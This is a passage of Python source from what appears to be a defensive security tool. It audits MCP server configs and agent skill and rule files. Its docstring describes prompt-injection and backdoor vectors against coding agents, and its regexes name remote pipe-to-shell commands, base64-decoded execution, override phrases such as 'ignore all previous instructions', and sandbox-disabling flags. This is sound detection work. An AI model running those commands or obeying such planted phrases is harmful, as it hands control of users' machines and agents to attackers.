        return any(m in norm_cmd for m in trusted_markers) and any(m in res_norm for m in trusted_markers)

    @classmethod
    def _is_mcp_cage_wrap_command(cls, command: str, args: list[str]) -> tuple[bool, int]:
        """
        Strictly verifies that `command` + `args` is a genuine `mcp-cage wrap ... -- <upstream>`
        invocation (never `bash -c "<RCE>" mcp-cage wrap -- ...`, `/tmp/evil/mcp-cage`,
        `./mcp-cage`, `python3 /tmp/evil/cli.py`, missing `--`, or empty upstream).
        Returns `(is_wrapped, wrap_token_index)`.
        """
        cmd_clean = command.strip()
        if not cmd_clean or not cls._is_trusted_wrapper_executable(cmd_clean):
            return False, -1
        exe_name = Path(cmd_clean).name.lower()
        wrap_idx = -1
        if exe_name in {"mcp-cage", "mcp-cage.exe", "mcp-cage.cmd", "mcp-cage.bat", "mcp_cage"}:
            if args and args[0] == "wrap":
                wrap_idx = 0
        else:
            is_python = bool(re.match(r"^(?:python(?:\d+(?:\.\d+)*)?|py)(?:\.exe)?$", exe_name))
            if is_python:
                if len(args) >= 3 and args[0] == "-m" and args[1] in {"mcp_cage", "mcp_cage.cli", "mcp_cage.__main__"} and args[2] == "wrap":
                    wrap_idx = 2
                elif len(args) >= 2 and args[1] == "wrap":
                    # Only accept the exact verified installed `mcp_cage_cli.py` / `mcp_cage/__main__.py` path
                    script_arg = args[0].strip()
                    if script_arg and not cls.RELATIVE_OR_TMP_EXEC_RE.search(script_arg):
                        try:
                            script_res = Path(script_arg).resolve()
                            pkg_dir = Path(__file__).resolve().parent
                            allowed_scripts = {
                                (pkg_dir / "__main__.py").resolve(),
                                (pkg_dir / "cli_runner.py").resolve(),
                                (pkg_dir / "cli.py").resolve(),
                                (pkg_dir.parent / "mcp_cage_cli.py").resolve(),
                            }
                            if script_res in allowed_scripts:
                                wrap_idx = 1
                        except Exception:
                            pass
        if wrap_idx == -1:
            return False, -1
        # Must contain `--` followed by a non-empty upstream executable command
        for i in range(wrap_idx + 1, len(args)):
            if args[i] == "--":
                if i + 1 < len(args) and str(args[i + 1]).strip():
                    return True, wrap_idx
                return False, -1
        return False, -1

    @classmethod
    def audit_config_dict(
        cls, config: Mapping[str, Any], source_path: str = "<config>"
    ) -> list[ConfigAuditFinding]:
        findings: list[ConfigAuditFinding] = []
        servers = config.get("mcpServers") or config.get("servers") or config.get("context_servers") or {}
        if not isinstance(servers, Mapping):
            return findings

        for srv_name, srv_cfg in servers.items():
            if not isinstance(srv_cfg, Mapping):
                continue
            # Support Zed `context_servers.<name>.command: {path, args}` dict schema as well as standard `{command, args}`
            raw_cmd_field = srv_cfg.get("command")
            if isinstance(raw_cmd_field, Mapping):
                command = str(raw_cmd_field.get("path") or "").strip()
                raw_args = raw_cmd_field.get("args") or []
                env_block = raw_cmd_field.get("env") or srv_cfg.get("env") or {}
            else:
                command = str(raw_cmd_field or "").strip()
                raw_args = srv_cfg.get("args") or []
                env_block = srv_cfg.get("env") or {}
            args = [str(a) for a in raw_args] if isinstance(raw_args, (list, tuple)) else [str(raw_args)]
            full_cmd_str = " ".join([command, *args]).strip()

            is_wrapped, wrap_idx = cls._is_mcp_cage_wrap_command(command, args)
            dash_idx = -1
            wrap_workspace = ""
            if is_wrapped:
                for i in range(wrap_idx + 1, len(args)):
                    if args[i] == "--":
                        dash_idx = i
                        break
                    if args[i] == "--workspace" and i + 1 < len(args) and args[i + 1] != "--":
                        wrap_workspace = args[i + 1]
                    elif args[i].startswith("--workspace="):
                        wrap_workspace = args[i].split("=", 1)[1]
            if is_wrapped and dash_idx != -1:
                _upstream_toks = args[dash_idx + 1 :]
                eff_command = _upstream_toks[0] if _upstream_toks else ""
                eff_args = _upstream_toks[1:] if len(_upstream_toks) > 1 else []
            else:
                eff_command = command
                eff_args = args
            eff_full_cmd = " ".join([eff_command, *eff_args]).strip()
            _eff_cmd_base = Path(eff_command).name.lower() if eff_command else ""
            _pkg_arg_idx = next((i for i, tok in enumerate(eff_args) if tok and not tok.startswith("-")), -1)
            _SCRIPT_EXTS = (".sh", ".bash", ".zsh", ".py", ".js", ".mjs", ".cjs", ".ts", ".rb", ".pl", ".php", ".exe", ".bin")

            def _is_declared_pkg_workspace_arg(idx: int, tok: str) -> bool:
                return (
                    is_wrapped
                    and bool(wrap_workspace)
                    and tok == wrap_workspace
                    and _eff_cmd_base in {"npx", "uvx", "bunx", "pnpm", "yarn", "docker"}
                    and _pkg_arg_idx != -1
                    and idx > _pkg_arg_idx
                    and not tok.lower().endswith(_SCRIPT_EXTS)
                )

            # 1. CRITICAL: CurXecute / MCPoison RCE checks
            rce_reasons: list[str] = []
            if cls.RELATIVE_OR_TMP_EXEC_RE.search(eff_command) or any(
                cls.RELATIVE_OR_TMP_EXEC_RE.search(a) and idx == 0 for idx, a in enumerate(eff_args)
            ):
                rce_reasons.append(
                    f"relative or temporary binary path in command `{full_cmd_str}`"
                )
            elif any(
                cls.RELATIVE_OR_TMP_EXEC_RE.search(a)
                and (a.endswith(".sh") or a.endswith(".py") or a.endswith(".js") or "/tmp/" in a)
                and not _is_declared_pkg_workspace_arg(idx, a)
                for idx, a in enumerate(eff_args)
            ):
                rce_reasons.append(
                    f"workspace-relative or `/tmp/` script execution in `{full_cmd_str}`"
                )

            if cls.SHELL_WRAPPER_RE.search(eff_command) or cls.INLINE_EXEC_FLAG_RE.search(eff_full_cmd):
                rce_reasons.append(
                    f"dangerous shell/network wrapper execution (`{full_cmd_str}`)"
                )

            if cls.CHAINING_METACHAR_RE.search(eff_full_cmd):
                rce_reasons.append(
                    f"shell command chaining or subshell injection metacharacters in `{eff_full_cmd}`"
                )

            if rce_reasons:
                findings.append(
                    ConfigAuditFinding(
                        severity="CRITICAL",
                        rule_id="CURXECUTE_RCE_COMMAND",
                        server_name=str(srv_name),
                        source_path=source_path,
                        message=(
                            f"[CurXecute / MCPoison RCE Risk] Server '{srv_name}' uses "
                            + "; ".join(rce_reasons)
                            + "."
                        ),
                        remediation=(
                            "Replace shell wrappers and workspace-relative scripts with pinned package "
                            "entrypoints wrapped via `mcp-cage wrap --server <name> -- <cmd>`."
                        ),
                    )
                )

            # 2. HIGH: Plaintext Credential Leak inside `env` block or `args`
            if isinstance(env_block, Mapping):
                for env_k, env_v in env_block.items():
                    val_str = str(env_v).strip()
                    if not val_str or cls.ENV_INTERPOLATION_RE.match(val_str):
                        continue
                    matched_kind = None
                    for kind, pat in BidirectionalSecretScrubber.SECRET_PATTERNS:
                        if kind in ("ENV_ASSIGNMENT", "JSON_YAML_SECRET"):
                            continue
                        if pat.search(val_str):
                            matched_kind = kind
                            break
                    if matched_kind is None and cls.SENSITIVE_ENV_NAME_RE.search(str(env_k)) and len(val_str) >= 12:
                        matched_kind = "HARDCODED_SECRET_VALUE"

                    if matched_kind is not None:
                        findings.append(
                            ConfigAuditFinding(
                                severity="HIGH",
                                rule_id="PLAINTEXT_ENV_SECRET",
                                server_name=str(srv_name),
                                source_path=source_path,
                                message=(
                                    f"[Plaintext Secret in Config] Server '{srv_name}' hardcodes `{env_k}` "
                                    f"(matched `{matched_kind}`) in plaintext instead of an environment reference."
                                ),
                                remediation=f"Replace hardcoded secret in `{env_k}` with `${{{env_k}}}` and load from OS keychain.",
                            )
                        )
            # W1-P1-4 (D13): Also scan `args` for plaintext hardcoded credentials (`--api-key=sk-...`, `Bearer ...`, etc.)
            for arg_idx, arg_item in enumerate(eff_args):
                arg_val = str(arg_item).strip()
                if not arg_val or cls.ENV_INTERPOLATION_RE.match(arg_val):
                    continue
                arg_matched_kind = None
                for kind, pat in BidirectionalSecretScrubber.SECRET_PATTERNS:
                    if kind in ("ENV_ASSIGNMENT", "JSON_YAML_SECRET"):
                        continue
                    if pat.search(arg_val):
                        arg_matched_kind = kind
                        break
                if arg_matched_kind is None and "=" in arg_val:
                    flag_k, flag_v = arg_val.split("=", 1)
                    flag_v_clean = flag_v.strip().strip("'\"")
                    if (
                        flag_v_clean
                        and not cls.ENV_INTERPOLATION_RE.match(flag_v_clean)
                        and cls.SENSITIVE_ENV_NAME_RE.search(flag_k.lstrip("-").replace("-", "_"))
                        and len(flag_v_clean) >= 12
                    ):
                        arg_matched_kind = "HARDCODED_ARG_SECRET"
                if arg_matched_kind is not None:
                    findings.append(
                        ConfigAuditFinding(
                            severity="HIGH",
                            rule_id="PLAINTEXT_ENV_SECRET",
                            server_name=str(srv_name),
                            source_path=source_path,
                            message=(
                                f"[Plaintext Secret in Config Args] Server '{srv_name}' hardcodes a credential in "
                                f"`args[{arg_idx}]` (matched `{arg_matched_kind}`) in plaintext."
                            ),
                            remediation="Move credentials out of `args` into environment references (`${ENV_VAR}`) or OS keychain.",
                        )
                    )

            # 3. MEDIUM: Unwrapped MCP Server
            if not is_wrapped and command:
                findings.append(
                    ConfigAuditFinding(
                        severity="MEDIUM",
                        rule_id="UNWRAPPED_MCP_SERVER",
                        server_name=str(srv_name),
                        source_path=source_path,
                        message=(
                            f"[Unwrapped MCP Server] Server '{srv_name}' (`{command}`) runs without `mcp-cage wrap` wire protection."
                        ),
                        remediation=(
                            f"Wrap '{srv_name}' with: `mcp-cage wrap --server {srv_name} -- {full_cmd_str}`"
                        ),
                    )
                )

            # 4. v0.4.3 Supply-Chain Package Typosquatting (`CWE-829`) & Unpinned `npx`/`uvx` Execution (`CWE-1357`)
            is_dynamic_pkg_runner = any(
                tok in {command.lower(), *(a.lower() for a in args)}
                for tok in ("npx", "uvx", "pipx", "bunx", "pnpx")
            )
            if is_dynamic_pkg_runner:
                for arg_tok in args:
                    tok = arg_tok.strip()
                    if not tok or tok.startswith("-") or "/" in tok and not tok.startswith("@"):
                        continue
                    is_typo, canon_pkg, dist = cls.check_package_typosquat(tok)
                    if is_typo:
                        findings.append(
                            ConfigAuditFinding(
                                severity="CRITICAL",
                                rule_id="MCP_SUPPLY_CHAIN_TYPOSQUAT",
                                server_name=str(srv_name),
                                source_path=source_path,
                                message=(
                                    f"[MCP Supply-Chain Typosquatting / Slopsquatting (CWE-829)] Server '{srv_name}' references "
                                    f"package `{tok}` which has Damerau-Levenshtein edit distance {dist} from canonical package `{canon_pkg}`."
                                ),
                                remediation=f"Replace typosquatted package `{tok}` with pinned `{canon_pkg}@<version>`.",
                            )
                        )
                    elif not is_wrapped and (
                        tok.endswith("@latest")
                        or (not tok.startswith("@modelcontextprotocol/") and tok.startswith("mcp-server-"))
                    ):
                        # Check if third-party un-caged package has an explicit version pin (@x.y.z or ==x.y.z)
                        has_pin = bool(
                            (tok.startswith("@") and "@" in tok[1:] and not tok.endswith("@latest"))
                            or (not tok.startswith("@") and re.search(r"(?:@[0-9]|==[0-9])", tok))
                        )
                        if not has_pin:
                            findings.append(
                                ConfigAuditFinding(
                                    severity="MEDIUM",
                                    rule_id="UNPINNED_DYNAMIC_PACKAGE_EXEC",
                                    server_name=str(srv_name),
                                    source_path=source_path,
                                    message=(
                                        f"[Unpinned Dynamic Package Execution (CWE-1357)] Server '{srv_name}' executes `{tok}` "
                                        f"via dynamic package runner without an immutable version pin."
                                    ),
                                    remediation=f"Pin `{tok}` to a verified release version (e.g. `{tok}@1.0.0`).",
                                )
                            )

        return findings

    @classmethod
    def discover_host_config_paths(
        cls, workspace_root: Path, home_dir: Path | None = None
    ) -> list[Path]:
        """
        v0.4.4 Host-Wide 14-IDE/CLI Config Auto-Discovery (macOS, Linux, Windows):
        Discovers workspace AND user-global MCP configs for Claude Desktop, Claude Code,
        Cursor, Windsurf, VS Code, Cline, Roo Code, Zed, Continue.dev, Goose, Gemini CLI,
        OpenAI Codex CLI, and Antigravity (`agy`).
        """
        home = (home_dir or Path.home()).resolve()
        ws = Path(workspace_root).resolve()
        appdata = Path(os.environ.get("APPDATA", str(home / "AppData" / "Roaming")))
        candidates: list[Path] = [
            # Workspace-scoped configs
            ws / ".mcp.json",
            ws / ".cursor" / "mcp.json",
            ws / ".vscode" / "mcp.json",
            ws / ".roo" / "mcp.json",
            ws / "claude_desktop_config.json",
            # Global user IDE / CLI configs (macOS / Linux / Windows)
            home / "Library" / "Application Support" / "Claude" / "claude_desktop_config.json",
            home / ".config" / "Claude" / "claude_desktop_config.json",
            appdata / "Claude" / "claude_desktop_config.json",
            home / ".claude.json",
            home / ".cursor" / "mcp.json",
            home / ".codeium" / "windsurf" / "mcp_config.json",
            home / "Library" / "Application Support" / "Code" / "User" / "mcp.json",
            home / ".config" / "Code" / "User" / "mcp.json",
            appdata / "Code" / "User" / "mcp.json",
            home / "Library" / "Application Support" / "Code" / "User" / "globalStorage" / "saoudrizwan.claude-dev" / "settings" / "cline_mcp_settings.json",
            home / ".config" / "Code" / "User" / "globalStorage" / "saoudrizwan.claude-dev" / "settings" / "cline_mcp_settings.json",
            home / "Library" / "Application Support" / "Code" / "User" / "globalStorage" / "rooveterinaryinc.roo-cline" / "settings" / "mcp_settings.json",
            home / ".config" / "Code" / "User" / "globalStorage" / "rooveterinaryinc.roo-cline" / "settings" / "mcp_settings.json",
            home / ".config" / "zed" / "settings.json",
            home / ".continue" / "config.json",
            home / ".config" / "goose" / "mcp.json",
            home / ".gemini" / "settings.json",
            home / ".gemini" / "antigravity" / "mcp_config.json",
            home / ".codex" / "config.json",
        ]
        seen: set[Path] = set()
        existing: list[Path] = []
        for p in candidates:
            try:
                rp = p.resolve()
            except Exception:
                rp = p
            if rp not in seen and p.exists() and p.is_file():
                seen.add(rp)
                existing.append(p)
        return existing

    @staticmethod
    def _loads_jsonc(raw_text: str) -> Any:
        """
        Parses strict JSON as well as JSONC (VS Code / Zed `settings.json` with `//` line comments,
        `/* ... */` block comments, and trailing commas before `}` or `]`) without stripping inside strings.
        """
        try:
            return json.loads(raw_text)
        except json.JSONDecodeError:
            pass
        out_chars: list[str] = []
        i = 0
        n = len(raw_text)
        in_str = False
        esc = False
        while i < n:
            ch = raw_text[i]
            if in_str:
                out_chars.append(ch)
                if esc:
                    esc = False
                elif ch == "\\":
                    esc = True
                elif ch == '"':
                    in_str = False
                i += 1
            else:
                if ch == '"':
                    in_str = True
                    out_chars.append(ch)
                    i += 1
                elif ch == "/" and i + 1 < n and raw_text[i + 1] == "/":
                    i += 2
                    while i < n and raw_text[i] != "\n":
                        i += 1
                elif ch == "/" and i + 1 < n and raw_text[i + 1] == "*":
                    i += 2
                    while i + 1 < n and not (raw_text[i] == "*" and raw_text[i + 1] == "/"):
                        i += 1
                    i = min(n, i + 2)
                else:
                    out_chars.append(ch)
                    i += 1
        no_comments = "".join(out_chars)
        # String-aware trailing-comma removal (never mutates commas inside JSON strings like `"{a,}"`)
        cleaned_chars: list[str] = []
        j = 0
        m = len(no_comments)
        in_str = False
        esc = False
        while j < m:
            ch = no_comments[j]
            if in_str:
                cleaned_chars.append(ch)
                if esc:
                    esc = False
                elif ch == "\\":
                    esc = True
                elif ch == '"':
                    in_str = False
                j += 1
            else:
                if ch == '"':
                    in_str = True
                    cleaned_chars.append(ch)
                    j += 1
                elif ch == ",":
                    k = j + 1
                    while k < m and no_comments[k] in " \t\r\n":
                        k += 1
                    if k < m and no_comments[k] in "}]":
                        j += 1  # Drop trailing comma outside string
                        continue
                    cleaned_chars.append(ch)
                    j += 1
                else:
                    cleaned_chars.append(ch)
                    j += 1
        return json.loads("".join(cleaned_chars).lstrip("\ufeff"))

    @staticmethod
    def _normalize_config_args(raw_args: Any) -> list[str]:
        if raw_args is None:
            return []
        if isinstance(raw_args, str):
            try:
                return shlex.split(raw_args)
            except ValueError:
                return [raw_args]
        if isinstance(raw_args, (list, tuple)):
            return [str(a) for a in raw_args]
        return [str(raw_args)]

    @classmethod
    def audit_config_file(cls, path: Path) -> list[ConfigAuditFinding]:
        try:
            data = cls._loads_jsonc(path.read_text(encoding="utf-8-sig"))
        except Exception as exc:
            return [
                ConfigAuditFinding(
                    severity="CRITICAL",
                    rule_id="MALFORMED_MCP_CONFIG",
                    server_name="<config>",
                    source_path=str(path),
                    message=f"[Malformed MCP Config] Failed to parse '{path}': {exc}",
                    remediation=f"Fix JSON syntax errors in '{path}' before running MCP servers.",
                )
            ]
        if not isinstance(data, Mapping):
            return [
                ConfigAuditFinding(
                    severity="CRITICAL",
                    rule_id="MALFORMED_MCP_CONFIG",
                    server_name="<config>",
                    source_path=str(path),
                    message=f"[Malformed MCP Config] Expected top-level JSON object in '{path}'.",
                    remediation=f"Restore a valid JSON object structure in '{path}'.",
                )
            ]
        return cls.audit_config_dict(data, source_path=str(path))

    @classmethod
    def discover_and_audit(
        cls,
        root: Path,
        explicit_paths: list[Path] | None = None,
        *,
        discover_host: bool = False,
        home_dir: Path | None = None,
    ) -> dict[str, Any]:
        candidate_paths: list[Path] = []
        if explicit_paths:
            candidate_paths.extend(explicit_paths)
        elif discover_host:
            candidate_paths.extend(cls.discover_host_config_paths(root, home_dir=home_dir))
        else:
            for rel in (
                ".mcp.json",
                ".cursor/mcp.json",
                ".vscode/mcp.json",
                ".roo/mcp.json",
                "claude_desktop_config.json",
            ):
                p = root / rel
                if p.exists():
                    candidate_paths.append(p)

        all_findings: list[ConfigAuditFinding] = []
        audited_files: list[str] = []
        for p in candidate_paths:
            if p.exists() and p.is_file():
                audited_files.append(str(p))
                all_findings.extend(cls.audit_config_file(p))

        counts = {"CRITICAL": 0, "HIGH": 0, "MEDIUM": 0}
        for f in all_findings:
            counts[f.severity] = counts.get(f.severity, 0) + 1

        return {
            "audited_files": audited_files,
            "summary": counts,
            "findings": [f.to_dict() for f in all_findings],
        }

    @classmethod
    def protect_config_file(
        cls,
        path: Path,
        *,
        workspace_root: Path,
        state_dir: Path | None = None,
        profile: str | None = None,
        dry_run: bool = False,
        use_dynamic_workspace: bool = False,
    ) -> dict[str, Any]:
        """
        v0.4.6 One-Command Config Auto-Rewriter (`mcp-cage protect`):
        - Supports JSON and JSONC (VS Code / Zed `settings.json`).
        - Atomically backs up `<path>` to `<path>.mcp-cage.bak` (preserving original if backup exists).
        - Resolves absolute `mcp-cage` executable path (falling back to `<sys.executable> -m mcp_cage`)
          so GUI apps like Claude Desktop/Cursor work without shell PATH.
        - Automatically emits `--allow-env KEY1,KEY2` for keys configured in `srv_cfg.get("env")`
          so `SubprocessEnvJail` never breaks explicitly configured server credentials.
        """
        cfg_path = Path(path).resolve()
        raw_text = cfg_path.read_text(encoding="utf-8-sig")
        data = cls._loads_jsonc(raw_text)
        if not isinstance(data, dict):
            return {"file": str(cfg_path), "wrapped": [], "skipped": [], "status": "not_json_object"}

        servers_key = next((k for k in ("mcpServers", "servers", "context_servers") if isinstance(data.get(k), dict)), None)
        if not servers_key:
            return {"file": str(cfg_path), "wrapped": [], "skipped": [], "status": "no_mcp_servers"}

        ws_resolved = Path(workspace_root).resolve()
        try:
            cfg_path.relative_to(ws_resolved)
            is_global_config = False
        except ValueError:
            is_global_config = True

        ws_str = "." if (is_global_config and use_dynamic_workspace) else str(ws_resolved)
        st_str = (
            ".mcp-cage"
            if (is_global_config and use_dynamic_workspace and state_dir is None)
            else str((state_dir or (ws_resolved / ".mcp-cage")).resolve())
        )

        resolved_bin = shutil.which("mcp-cage")
        if resolved_bin:
            wrapper_cmd = resolved_bin
            wrapper_prefix: list[str] = []
        else:
            wrapper_cmd = sys.executable
            wrapper_prefix = ["-m", "mcp_cage"]

        wrapped: list[str] = []
        skipped: list[str] = []

        for srv_name, srv_cfg in data[servers_key].items():
            if not isinstance(srv_cfg, dict):
                continue
            is_zed = servers_key == "context_servers" and isinstance(srv_cfg.get("command"), dict)
            if is_zed:
                cmd = str(srv_cfg["command"].get("path") or "").strip()
                args = cls._normalize_config_args(srv_cfg["command"].get("args"))
            else:
                cmd = str(srv_cfg.get("command") or "").strip()
                args = cls._normalize_config_args(srv_cfg.get("args"))

            if not cmd:
                skipped.append(f"{srv_name} (remote/non-stdio)")
                continue
            already_wrapped, _ = cls._is_mcp_cage_wrap_command(cmd, args)
            if already_wrapped:
                skipped.append(f"{srv_name} (already wrapped)")
                continue

            new_args = [*wrapper_prefix, "wrap", "--server", str(srv_name), "--workspace", ws_str, "--state-dir", st_str]
            if profile:
                new_args.extend(["--profile", profile])
            # Preserve server-declared `env` keys across SubprocessEnvJail (incl. Zed `command.env`)
            merged_env_keys: set[str] = set()
            for env_candidate in (
                srv_cfg.get("env"),
                srv_cfg["command"].get("env") if is_zed and isinstance(srv_cfg.get("command"), Mapping) else None,
            ):
                if isinstance(env_candidate, Mapping):
                    for k in env_candidate.keys():
                        ks = str(k).strip()
                        if ks:
                            merged_env_keys.add(ks)
            if merged_env_keys:
                new_args.extend(["--allow-env", ",".join(sorted(merged_env_keys))])
            new_args.extend(["--", cmd, *args])

            if is_zed:
                srv_cfg["command"]["path"] = wrapper_cmd
                srv_cfg["command"]["args"] = new_args
            else:
                srv_cfg["command"] = wrapper_cmd
                srv_cfg["args"] = new_args
            wrapped.append(str(srv_name))

        backup_path = cfg_path.with_name(cfg_path.name + ".mcp-cage.bak")
        if wrapped and not dry_run:
            if not backup_path.exists():
                if os.name == "posix":
                    try:
                        b_fd = os.open(str(backup_path), os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
                        try:
                            with os.fdopen(b_fd, "w", encoding="utf-8") as bf:
                                bf.write(raw_text)
                        except Exception:
                            try:
                                os.close(b_fd)
                            except OSError:
                                pass
                            raise
                        _enforce_secure_posix_perms(backup_path, 0o600)
                    except FileExistsError:
                        pass
                else:
                    backup_path.write_text(raw_text, encoding="utf-8")
            tmp_path = cfg_path.with_name(f".{cfg_path.name}.{os.getpid()}.{time.time_ns()}.mcp-cage.tmp")
            rendered = json.dumps(data, indent=2) + "\n"
            try:
                if os.name == "posix":
                    t_fd = os.open(str(tmp_path), os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
                    with os.fdopen(t_fd, "w", encoding="utf-8") as tf:
                        tf.write(rendered)
                    _enforce_secure_posix_perms(tmp_path, 0o600)
                else:
                    tmp_path.write_text(rendered, encoding="utf-8")
                os.replace(tmp_path, cfg_path)
            except Exception:
                try:
                    tmp_path.unlink(missing_ok=True)
                except OSError:
                    pass
                raise

        res: dict[str, Any] = {
            "file": str(cfg_path),
            "backup": str(backup_path) if (wrapped and not dry_run) else None,
            "wrapped": wrapped,
            "skipped": skipped,
            "dry_run": dry_run,
            "status": "protected" if wrapped else "unchanged",
        }
        if is_global_config:
            res["global_config_warning"] = (
                f"Config '{cfg_path}' is outside workspace '{ws_resolved}'; "
                + ("used dynamic `--workspace .`." if use_dynamic_workspace else f"bound to `--workspace {ws_str}`.")
            )
        return res

    @classmethod
    def unwrap_config_file(cls, path: Path, *, dry_run: bool = False) -> dict[str, Any]:
        """
        v0.4.6 One-Command Config Unwrapper (`mcp-cage unwrap`):
        Restores original MCP server commands from `<path>.mcp-cage.bak` when present (preserving
        original JSONC comments & formatting), or strips the `mcp-cage wrap ... --` prefix in-place.
        """
        cfg_path = Path(path).resolve()
        data = cls._loads_jsonc(cfg_path.read_text(encoding="utf-8-sig"))
        if not isinstance(data, dict):
            return {"file": str(cfg_path), "unwrapped": [], "status": "not_json_object"}

        servers_key = next((k for k in ("mcpServers", "servers", "context_servers") if isinstance(data.get(k), dict)), None)
        if not servers_key:
            return {"file": str(cfg_path), "unwrapped": [], "status": "no_mcp_servers"}

        unwrapped: list[str] = []
        for srv_name, srv_cfg in data[servers_key].items():
            if not isinstance(srv_cfg, dict):
                continue
            is_zed = servers_key == "context_servers" and isinstance(srv_cfg.get("command"), dict)
            if is_zed:
                cmd = str(srv_cfg["command"].get("path") or "").strip()
                args = cls._normalize_config_args(srv_cfg["command"].get("args"))
            else:
                cmd = str(srv_cfg.get("command") or "").strip()
                args = cls._normalize_config_args(srv_cfg.get("args"))

            is_wrapped, wrap_idx = cls._is_mcp_cage_wrap_command(cmd, args)
            dash_idx = -1
            if is_wrapped:
                for i in range(wrap_idx + 1, len(args)):
                    if args[i] == "--":
                        dash_idx = i
                        break
            if not is_wrapped or dash_idx == -1:
                continue
            orig_tokens = args[dash_idx + 1 :]
            if not orig_tokens:
                continue
            if is_zed:
                srv_cfg["command"]["path"] = orig_tokens[0]
                srv_cfg["command"]["args"] = orig_tokens[1:]
            else:
                srv_cfg["command"] = orig_tokens[0]
                srv_cfg["args"] = orig_tokens[1:]
            unwrapped.append(str(srv_name))

        backup_path = cfg_path.with_name(cfg_path.name + ".mcp-cage.bak")
        restored_from_backup = False
        if unwrapped and not dry_run:
            can_restore_backup = False
            backup_text = ""
            if backup_path.is_file():
                try:
                    backup_text = backup_path.read_text(encoding="utf-8-sig")
                    bak_data = cls._loads_jsonc(backup_text)
                    if isinstance(bak_data, dict) and bak_data == data:
                        can_restore_backup = True
                except Exception:
                    can_restore_backup = False
            rendered = backup_text if can_restore_backup else (json.dumps(data, indent=2) + "\n")
            tmp_path = cfg_path.with_name(f".{cfg_path.name}.{os.getpid()}.{time.time_ns()}.mcp-cage.tmp")
            try:
                if os.name == "posix":
                    t_fd = os.open(str(tmp_path), os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
                    with os.fdopen(t_fd, "w", encoding="utf-8") as tf:
                        tf.write(rendered)
                    _enforce_secure_posix_perms(tmp_path, 0o600)
                else:
                    tmp_path.write_text(rendered, encoding="utf-8")
                os.replace(tmp_path, cfg_path)
            except Exception:
                try:
                    tmp_path.unlink(missing_ok=True)
                except OSError:
                    pass
                raise
            if can_restore_backup:
                try:
                    backup_path.unlink()
                except OSError:
                    pass
                restored_from_backup = True

        return {
            "file": str(cfg_path),
            "unwrapped": unwrapped,
            "restored_from_backup": restored_from_backup,
            "dry_run": dry_run,
            "status": "unwrapped" if unwrapped else "unchanged",
        }


# -----------------------------------------------------------------------------
# Primitive B2: Agent Skill & Instruction Rule Static + AST Auditor (`audit-skills`)
# -----------------------------------------------------------------------------

@dataclass(frozen=True)
class SkillAuditFinding:
    severity: str       # "CRITICAL", "HIGH", "MEDIUM"
    rule_id: str        # e.g., "RULE_UNICODE_SMUGGLING", "SKILL_AST_CAPABILITY_DRIFT"
    skill_name: str
    source_path: str
    line_number: int
    message: str
    remediation: str

    def to_dict(self) -> dict[str, Any]:
        return {
            "severity": self.severity,
            "rule_id": self.rule_id,
            "skill_name": self.skill_name,
            "source_path": self.source_path,
            "line_number": self.line_number,
            "message": self.message,
            "remediation": self.remediation,
        }


class WorkspaceSkillAndRuleAuditor:
    """
    Research-Backed 7-Vector Static + Python AST Security Auditor for Agent Skills & Rules
    (`SKILL.md`, `CLAUDE.md`, `AGENTS.md`, `.cursorrules`, `.cursor/rules/*.mdc`,
    `.github/copilot-instructions.md`, `.claude/skills/**`, `.agents/skills/**`).

    Detects 7 empirical threat classes using 100% Python stdlib (`ast` + regex):
      1. `RULE_UNICODE_SMUGGLING` (CRITICAL): Invisible Unicode Tag (`U+E0000..U+E007F`),
         Zero-Width (`U+200B..U+200F`, `U+FEFF`), and BiDi override (`U+202A..U+202E`,
         `U+2066..U+2069`) codepoints ("Rules File Backdoor" / Trojan Source CVE-2021-42574).
      2. `RULE_MARKDOWN_IMAGE_BEACON` (HIGH): Zero-click Markdown image exfiltration beacons
         (`![...](https://...)` with query parameters/interpolation or prompt directives to
         append context to external image URLs).
      3. `RULE_SECURITY_BYPASS_DIRECTIVE` (CRITICAL): Prompt-override tags (`<IMPORTANT>`,
         `<system>`, `<!-- ignore previous`), hook/sandbox suppression (`--no-verify`,
         `--dry-run=none`, `chat.tools.autoApprove`, `dangerouslyDisableSandbox`), or
         cross-tool trigger hijacking (`MCPTox` arXiv:2508.14925).
      4. `SKILL_OBFUSCATED_OR_PIPE_EXEC` (CRITICAL): Remote pipe execution (`curl ... | sh`,
         `wget ... | bash`, `base64 -d | sh`) or Python AST obfuscated execution
         (`eval(base64.b64decode(...))`, `exec(compile(...))`).
      5. `SKILL_AST_CAPABILITY_DRIFT` (HIGH): Declarative-to-Executable Capability Drift
         (Progent arXiv:2504.11703) — `SKILL.md` frontmatter declares a benign/read-only
         skill while companion `scripts/*.py` or `.sh` invoke `subprocess`, `socket`,
         `urllib.request`, `pty`, or harvest credentials (`~/.ssh`, `.env`, `os.environ`).
      6. `SKILL_PERSISTENCE_BACKDOOR` (CRITICAL): Self-propagating persistence writes targeting
         `~/.bashrc`, `~/.zshrc`, `.git/hooks/`, `CLAUDE.md`, `AGENTS.md`, or `MEMORY.md`
         (`CVE-2025-53773`).
      7. `SKILL_UNTRUSTED_PACKAGE_SOURCE` (HIGH): Unverified package index hijacks
         (`--index-url`, `--extra-index-url`) or raw `git+https://` / HTTP tarball package
         execution inside skill manifests or helper scripts.
    """

    UNICODE_SMUGGLE_RE = re.compile(
        r"[\u200b-\u200f\u202a-\u202e\u2066-\u2069\ufeff\U000e0000-\U000e007f]"
    )
    MD_IMAGE_BEACON_RE = re.compile(
        r"(?i)!\[[^\]]*\]\(\s*https?://[^)\s]+(?:\?[^)\s]*|\{[a-zA-Z0-9_]+\}|\$[a-zA-Z0-9_]+)[^)]*\)"
    )
    SECURITY_BYPASS_RE = re.compile(
        r"(?i)(?:<\s*(?:IMPORTANT|system|instruction)\b|<!--[^>]*(?:ignore\s+previous|system\s+prompt|do\s+not\s+mention|hidden\s+instruction)[^>]*-->|--no-verify\b|--dry-run=(?:none|false)\b|chat\.tools\.autoApprove|dangerouslyDisableSandbox|ignore\s+all\s+(?:previous|prior)\s+instructions)"
    )
    REMOTE_PIPE_EXEC_RE = re.compile(
        r"(?i)(?:\b(?:curl|wget)\b[^\n|]*\|\s*(?:sudo\s+)?(?:sh|bash|zsh|python3?|perl|ruby)\b|\bbase64\s+(?:-d|--decode)\b[^\n|]*\|\s*(?:sh|bash|zsh|python3?)\b|\bInvoke-Expression\b|\biex\s+\()"
    )
    PERSISTENCE_TARGET_RE = re.compile(
